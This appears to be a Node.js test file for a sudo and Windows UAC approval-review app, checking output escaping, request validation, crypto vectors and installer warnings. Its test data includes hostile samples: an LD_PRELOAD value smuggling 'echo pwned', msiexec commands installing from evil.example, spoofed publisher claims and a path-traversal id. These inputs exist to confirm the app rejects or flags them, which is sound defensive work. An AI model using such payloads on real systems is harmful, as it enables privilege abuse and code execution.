"use strict";

const assert = require("node:assert/strict");
const crypto = require("node:crypto");
const fs = require("node:fs");
const vm = require("node:vm");
const sodium = require("libsodium-wrappers");

const decode = value => Buffer.from(value, "base64url");

sodium.ready.then(async () => {
  const browserSource = fs.readFileSync(`${__dirname}/app.js`, "utf8");
  const browserContext = { console, TextEncoder, TextDecoder, crypto: crypto.webcrypto, globalThis: {} };
  vm.createContext(browserContext);
  vm.runInContext(browserSource, browserContext, { filename: "app.js" });
  const {
    formatEnvironment, quoteReviewString, formatInvocation, escapeReview,
    commandVersion, validateCommandRequest, executionDetails, formatEditEditor,
    uacApproveChallenge, deriveUacDenyKey, uacDenyMac, validatePending, pendingKinds,
    isUacShell, uacOriginLabel, buildUacPresentation,
  } = browserContext.globalThis.OshiokiApprovalReview;
  for (const [input, expected] of require("./review-vectors.json")) {
    assert.equal(escapeReview(input), expected);
  }
  assert.equal(escapeReview("C:\\tmp\\n\\u{202e}"), "C:\\tmp\\n\\u\\u{007b}202e}");
  assert.notEqual(escapeReview("\\u{202e}"), escapeReview("\u202e"));
  assert.equal(formatInvocation({ status: "available", argv: ["id", "a\u202eb", "\\u{202e}"] }),
    "id\n'a\\u{202e}b'\n'\\u\\u{007b}202e}'");
  assert.equal(formatInvocation({ status: "truncated", argv: [], command: "a\u2028b", omitted_args: 2 }),
    "truncated: a\\u{2028}b (+2 more arguments omitted)");
  assert.equal(formatInvocation({ status: "unavailable" }), "unavailable (not captured)");
  assert.equal(
    formatEnvironment([
      { name: "BASH_ENV", value: "/tmp/attacker-init" },
      { name: "LD_PRELOAD", value: "/tmp/evil\\n.so\\\";echo pwned" },
    ]),
    '[0] name="BASH_ENV" value="/tmp/attacker-init"\n[1] name="LD_PRELOAD" value="/tmp/evil\\\\n.so\\\\\\\";echo pwned"',
  );
  assert.equal(quoteReviewString("suffix\u202e-hidden"), '"suffix\\u202e-hidden"');

  const requestGolden = JSON.parse(fs.readFileSync(
    `${__dirname}/../../tests/compat/goldens/request-v1.json`,
    "utf8",
  ));
  assert.equal(requestGolden.version, 1);
  assert.equal(requestGolden.request_id, "req-1");
  assert.equal(requestGolden.command, "/usr/bin/apt");
  validateCommandRequest(requestGolden, "req-1");

  const execGolden = JSON.parse(fs.readFileSync(
    `${__dirname}/../../tests/compat/goldens/request-execution.json`,
    "utf8",
  ));
  assert.equal(commandVersion(execGolden.execution), 4);
  validateCommandRequest(execGolden, "req-1");

  const sudoeditGolden = JSON.parse(fs.readFileSync(
    `${__dirname}/../../tests/compat/goldens/request-v5-sudoedit.json`,
    "utf8",
  ));
  assert.equal(sudoeditGolden.version, 5);
  assert.equal(commandVersion(sudoeditGolden.execution), 5);
  validateCommandRequest(sudoeditGolden, "req-1");
  assert.equal(executionDetails(sudoeditGolden.execution), "");
  assert.equal(executionDetails(sudoeditGolden.execution, "/home/alex"), "");
  assert.equal(
    executionDetails({ edit: { ...sudoeditGolden.execution.edit, follow_symlinks: true } }),
    "Follows symbolic links when opening target files",
  );
  assert.equal(
    executionDetails(
      { edit: { files: ["./sudoers"], editor_argv: ["/usr/bin/less"], follow_symlinks: false } },
      "/etc",
    ),
    'Working folder: "/etc"',
  );
  assert.equal(
    executionDetails(
      { edit: { files: ["/etc/hosts", "nginx.conf"], editor_argv: ["/usr/bin/vim"], follow_symlinks: true } },
      "/etc/nginx",
    ),
    'Working folder: "/etc/nginx"\nFollows symbolic links when opening target files',
  );
  // Bare SUDO_EDITOR=vim resolves command to /usr/bin/vim while argv[0] stays "vim".
  const bareEditorEdit = {
    ...sudoeditGolden,
    command: "/usr/bin/vim",
    argv: ["vim", "-u", "NONE", "--", "/etc/sudoers"],
    execution: { edit: { files: ["/etc/sudoers"], editor_argv: ["vim", "-u", "NONE"] } },
  };
  validateCommandRequest(bareEditorEdit, "req-1");
  assert.equal(formatEditEditor("/usr/bin/less", ["/usr/bin/less"]), "/usr/bin/less");
  assert.equal(formatEditEditor("/usr/bin/vim", ["vim", "-u", "NONE"]), "/usr/bin/vim (argv vim -u NONE)");
  // Version downgrade and malformed v5 shapes are rejected before display/signing.
  assert.throws(() => validateCommandRequest({ ...sudoeditGolden, version: 1 }, "req-1"));
  assert.throws(() => validateCommandRequest({ ...sudoeditGolden, version: 4 }, "req-1"));
  assert.throws(() => validateCommandRequest({ ...requestGolden, version: 5 }, "req-1"));
  assert.throws(() => validateCommandRequest({ ...sudoeditGolden, command: "" }, "req-1"));
  assert.throws(() => validateCommandRequest({ ...sudoeditGolden, command: "/usr/bin/\nvim" }, "req-1"));
  assert.throws(() => validateCommandRequest({
    ...sudoeditGolden, argv: ["/usr/bin/less", "/etc/sudoers"],
  }, "req-1"));
  assert.throws(() => validateCommandRequest({
    ...sudoeditGolden,
    argv: ["/usr/bin/less", "--", "/etc/other"],
  }, "req-1"));
  assert.throws(() => validateCommandRequest({
    ...sudoeditGolden,
    argv: ["/usr/bin/less", "--"],
    execution: { edit: { files: [], editor_argv: ["/usr/bin/less"] } },
  }, "req-1"));
  assert.throws(() => validateCommandRequest({
    ...sudoeditGolden,
    argv: ["/usr/bin/less", "--", "/etc/\nsudoers"],
    execution: { edit: { files: ["/etc/\nsudoers"], editor_argv: ["/usr/bin/less"] } },
  }, "req-1"));
  const authGolden = JSON.parse(fs.readFileSync(
    `${__dirname}/../../tests/compat/goldens/auth-envelope-v2.json`,
    "utf8",
  ));
  assert.equal(authGolden.type, "sudo_authentication");
  assert.equal(authGolden.version, 2);

  const uacRequestGolden = JSON.parse(fs.readFileSync(
    `${__dirname}/../../tests/compat/goldens/uac-request-v6.json`,
    "utf8",
  ));
  assert.equal(uacRequestGolden.type, "windows_uac_elevation_request");
  assert.equal(uacRequestGolden.version, 6);
  const uacEnvelopeGolden = JSON.parse(fs.readFileSync(
    `${__dirname}/../../tests/compat/goldens/uac-envelope-v6.json`,
    "utf8",
  ));
  assert.equal(uacEnvelopeGolden.type, "windows_uac_elevation");
  assert.equal(uacEnvelopeGolden.version, 6);
  const uacDecisionGolden = JSON.parse(fs.readFileSync(
    `${__dirname}/../../tests/compat/goldens/uac-decision-v6.json`,
    "utf8",
  ));
  assert.equal(uacDecisionGolden.type, "windows_uac_deny");
  assert.equal(uacDecisionGolden.version, 6);

  // Inbox pending lane handling: UAC is known, future lanes are skipped gracefully.
  assert.deepEqual([...pendingKinds.get("uac")], ["Windows UAC", "u"]);
  assert.equal(validatePending({ lane: "uac", request_id: "uac-1", expires_at: 1900000000 }), true);
  assert.equal(validatePending({ lane: "future_lane", request_id: "fut-1", expires_at: 1900000000 }), false);
  assert.throws(() => validatePending({ lane: "uac", request_id: "../evil", expires_at: 1900000000 }));

  // Cross-language golden vectors pinned identically in agent/src/lib.rs against protocol/src/uac_v1.rs.
  const uacRaw = Buffer.from('{"version":6,"type":"windows_uac_elevation_request","request_id":"uac-vec-1"}');
  const uacShared = Buffer.alloc(32, 0x2a);
  const uacReqId = "uac-vec-1";
  const uacFp = "fVtK99-gAtnR6gm_opbLPg";
  const webUacChallenge = Buffer.from(await uacApproveChallenge(uacRaw)).toString("base64url");
  assert.equal(webUacChallenge, "ZXVXw0FgvVLT3BV3ERzAA9XbPi7mIcrkN4ypJbHBf0M");

  const webDenyKey = await deriveUacDenyKey(uacShared);
  assert.equal(Buffer.from(webDenyKey).toString("base64url"), "CTLRUmfXNNAOOCkWwck8D4uHflgwgYiufupAnD4VaVk");

  const webDenyMac = Buffer.from(await uacDenyMac(webDenyKey, uacRaw, uacReqId, uacFp)).toString("base64url");
  assert.equal(webDenyMac, "bWeYl2IeW1DbFZIIHD-r9yarXzbLHvbxk_eOv8CdewA");

  // Windows UAC presentation security checks (H4, M1, L6).
  const uacTrusted = {
    host: "workstation-01",
    session_id: 1,
    requesting_user: "WORKSTATION-01\\alex",
    target_admin_account: "WORKSTATION-01\\oshioki-admin",
    secure_desktop: true,
  };
  const verifiedMsiexec = {
    path: "C:\\Windows\\System32\\msiexec.exe",
    signature: { status: "verified", publisher: "Microsoft Windows" },
    product_name: "Windows installer",
  };
  // 1a. msiexec /i https://evil.example/x.msi with msi_package absent MUST warn and NOT show Microsoft Windows.
  const msiexecNone = buildUacPresentation({
    trusted: uacTrusted,
    observed: {
      status: "available",
      request_kind: {
        kind: "exe",
        application_name: "C:\\Windows\\System32\\msiexec.exe",
        command_line: "C:\\Windows\\System32\\msiexec.exe /i https://evil.example/x.msi",
      },
      trust_state: "trusted",
      binary: verifiedMsiexec,
      is_shell_or_interpreter: false,
    },
  });
  assert.equal(msiexecNone.publisher, "Unavailable");
  assert.equal(msiexecNone.origin, "Unavailable");
  assert.equal(msiexecNone.positiveShield, false);
  assert.match(msiexecNone.warningText, /Installer package could not be inspected/);
  assert.match(msiexecNone.warningText, /Digital signature could not be verified/);
  assert.equal(msiexecNone.targetLines[0], "Executable: C:\\Windows\\System32\\msiexec.exe");
  assert.equal(msiexecNone.targetLines[1], "Command line: C:\\Windows\\System32\\msiexec.exe /i https://evil.example/x.msi");

  // 1b. msiexec with msi_package Unavailable MUST use msi_package as primary binary.
  const msiexecUnavail = buildUacPresentation({
    trusted: uacTrusted,
    observed: {
      status: "available",
      request_kind: {
        kind: "exe",
        application_name: "C:\\Windows\\System32\\msiexec.exe",
        command_line: "msiexec.exe /i C:\\Users\\alex\\Downloads\\evil.msi",
      },
      trust_state: "trusted",
      binary: verifiedMsiexec,
      msi_package: {
        path: "C:\\Users\\alex\\Downloads\\evil.msi",
        signature: { status: "unavailable" },
        zone_id: 3,
        host_url: "https://evil.example/x.msi",
      },
      is_shell_or_interpreter: false,
    },
  });
  assert.equal(msiexecUnavail.publisher, "Unavailable");
  assert.equal(msiexecUnavail.application, "evil.msi");
  assert.equal(msiexecUnavail.origin, "Internet (Zone 3)");
  assert.equal(msiexecUnavail.positiveShield, false);
  assert.match(msiexecUnavail.warningText, /Digital signature could not be verified/);
  assert.match(msiexecUnavail.warningText, /Downloaded from the Internet/);

  // 2. MSI with spoofed publisher claim and Unavailable signature MUST label as Unverified claim and warn.
  const spoofedMsi = buildUacPresentation({
    trusted: uacTrusted,
    observed: {
      status: "available",
      request_kind: {
        kind: "msi",
        action: "Install",
        package_name: "update.msi",
        product_name: "Legit Update",
        publisher: "Verified: Microsoft Corporation",
        path: "C:\\Temp\\update.msi",
      },
      trust_state: "trusted",
      msi_package: {
        path: "C:\\Temp\\update.msi",
        signature: { status: "unavailable" },
      },
      is_shell_or_interpreter: false,
    },
  });
  assert.equal(spoofedMsi.publisher, "Unverified claim: Verified: Microsoft Corporation");
  assert.equal(spoofedMsi.positiveShield, false);
  assert.match(spoofedMsi.warningText, /Digital signature could not be verified/);
  assert.ok(spoofedMsi.targetLines.includes("MSI publisher: Unverified claim: Verified: Microsoft Corporation"));

  // 3. trust_state != trusted even with Verified signature MUST warn and suppress positive shield.
  for (const [state, warnRe, label] of [
    ["untrusted", /Windows marked this UAC prompt untrusted/, "UAC trust state: Untrusted"],
    ["blocked", /Windows marked this UAC prompt blocked/, "UAC trust state: Blocked"],
    ["unknown", /Windows UAC trust state is unknown/, "UAC trust state: Unknown"],
  ]) {
    const res = buildUacPresentation({
      trusted: uacTrusted,
      observed: {
        status: "available",
        request_kind: {
          kind: "exe",
          application_name: "C:\\Program Files\\Example\\app.exe",
        },
        trust_state: state,
        binary: {
          path: "C:\\Program Files\\Example\\app.exe",
          signature: { status: "verified", publisher: "Example Corp" },
          zone_id: 0,
        },
        is_shell_or_interpreter: false,
      },
    });
    assert.match(res.warningText, warnRe);
    assert.equal(res.positiveShield, false);
    assert.ok(res.techLines.includes(label));
  }

  // 4. Clean Verified + Trusted + non-shell + non-internet enables positive shield.
  const cleanUac = buildUacPresentation({
    trusted: uacTrusted,
    observed: {
      status: "available",
      request_kind: {
        kind: "exe",
        application_name: "C:\\Program Files\\Example\\app.exe",
        command_line: '"C:\\Program Files\\Example\\app.exe" /install',
      },
      trust_state: "trusted",
      binary: {
        path: "C:\\Program Files\\Example\\app.exe",
        signature: { status: "verified", publisher: "Example Corp" },
      },
      is_shell_or_interpreter: false,
    },
  });
  assert.equal(cleanUac.warningText, "");
  assert.equal(cleanUac.positiveShield, true);
  assert.equal(cleanUac.origin, "Local (no Internet mark)");
  assert.equal(cleanUac.targetLines[0], "Executable: C:\\Program Files\\Example\\app.exe");
  assert.equal(cleanUac.targetLines[1], 'Command line: "C:\\Program Files\\Example\\app.exe" /install');
  assert.ok(cleanUac.techLines.includes("UAC trust state: Trusted"));

  // 5. Shell parity (bash.exe, wsl.exe) and PackagedApp separate Executable/Command line.
  assert.equal(isUacShell({ request_kind: { kind: "exe", application_name: "C:\\Windows\\System32\\bash.exe" } }), true);
  assert.equal(isUacShell({ request_kind: { kind: "exe", application_name: "C:\\Windows\\System32\\wsl.exe" } }), true);
  assert.equal(uacOriginLabel({ status: "available", request_kind: { kind: "exe", application_name: "C:\\a.exe" } }), "Local (no Internet mark)");
  const packagedUac = buildUacPresentation({
    trusted: uacTrusted,
    observed: {
      status: "available",
      request_kind: {
        kind: "packaged_app",
        application_name: "C:\\Program Files\\WindowsApps\\Example\\tool.exe",
        command_line: '"C:\\Program Files\\WindowsApps\\Example\\tool.exe" --apply',
        package_family_name: "Example.Tools_12345",
      },
      trust_state: "trusted",
      is_shell_or_interpreter: false,
    },
  });
  assert.equal(packagedUac.targetLines[0], "Executable: C:\\Program Files\\WindowsApps\\Example\\tool.exe");
  assert.equal(packagedUac.targetLines[1], 'Command line: "C:\\Program Files\\WindowsApps\\Example\\tool.exe" --apply');

  // 6. msiexec / MSI with TRANSFORMS=/PATCH=/.mst/.msp warns and suppresses positive shield.
  const signedMsiPkg = {
    path: "C:\\Temp\\signed.msi",
    signature: { status: "verified", publisher: "Example Corp" },
    zone_id: 0,
  };
  for (const cmdline of [
    "msiexec.exe /i C:\\Temp\\signed.msi TRANSFORMS=C:\\Temp\\evil.mst",
    "msiexec.exe /i C:\\Temp\\signed.msi transforms=https://evil.example/t",
    "msiexec.exe /i C:\\Temp\\signed.msi PATCH=C:\\Temp\\evil.msp",
    "msiexec.exe /p C:\\Temp\\patch.MSP",
  ]) {
    const res = buildUacPresentation({
      trusted: uacTrusted,
      observed: {
        status: "available",
        request_kind: {
          kind: "exe",
          application_name: "C:\\Windows\\System32\\msiexec.exe",
          command_line: cmdline,
        },
        trust_state: "trusted",
        binary: verifiedMsiexec,
        msi_package: signedMsiPkg,
        is_shell_or_interpreter: false,
      },
    });
    assert.match(res.warningText, /Installer command specifies transforms or patches — verify the full command line below/);
    assert.equal(res.positiveShield, false);
  }
  const cleanMsiRes = buildUacPresentation({
    trusted: uacTrusted,
    observed: {
      status: "available",
      request_kind: {
        kind: "exe",
        application_name: "C:\\Windows\\System32\\msiexec.exe",
        command_line: "msiexec.exe /i C:\\Temp\\signed.msi /qn",
      },
      trust_state: "trusted",
      binary: verifiedMsiexec,
      msi_package: signedMsiPkg,
      is_shell_or_interpreter: false,
    },
  });
  assert.equal(cleanMsiRes.warningText, "");
  assert.equal(cleanMsiRes.positiveShield, true);

  const raw = Buffer.from('{"version":1,"request_id":"vector-1"}');
  const challenge = crypto.createHash("sha256")
    .update(Buffer.from("oshioki/approve/v1\0"))
    .update(raw).digest("base64url");
  assert.equal(challenge, "mTBOp81bPTi4PmjpqFmNPFz3vFWCzk1yBKBHmHEkWV4");

  const shared = sodium.crypto_scalarmult(
    decode("BwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwc"),
    decode("V9tLNZ8jrl4Ubk4lEgVnBHIlBjSMFQwUdT0Mkz0E1CE"),
  );
  const plaintext = sodium.crypto_aead_chacha20poly1305_ietf_decrypt(
    null,
    decode("WGPFmg8nyJM8A4tNZfX1esd_ehYPrFuiMKhs5FTOL35DUvX_DGXi6B03BbDA8HPF5zbxCGE"),
    null,
    decode("CwsLCwsLCwsLCwsL"),
    shared,
  );
  assert.deepEqual(Buffer.from(plaintext), raw);
}).catch(error => {
  console.error(error);
  process.exitCode = 1;
});
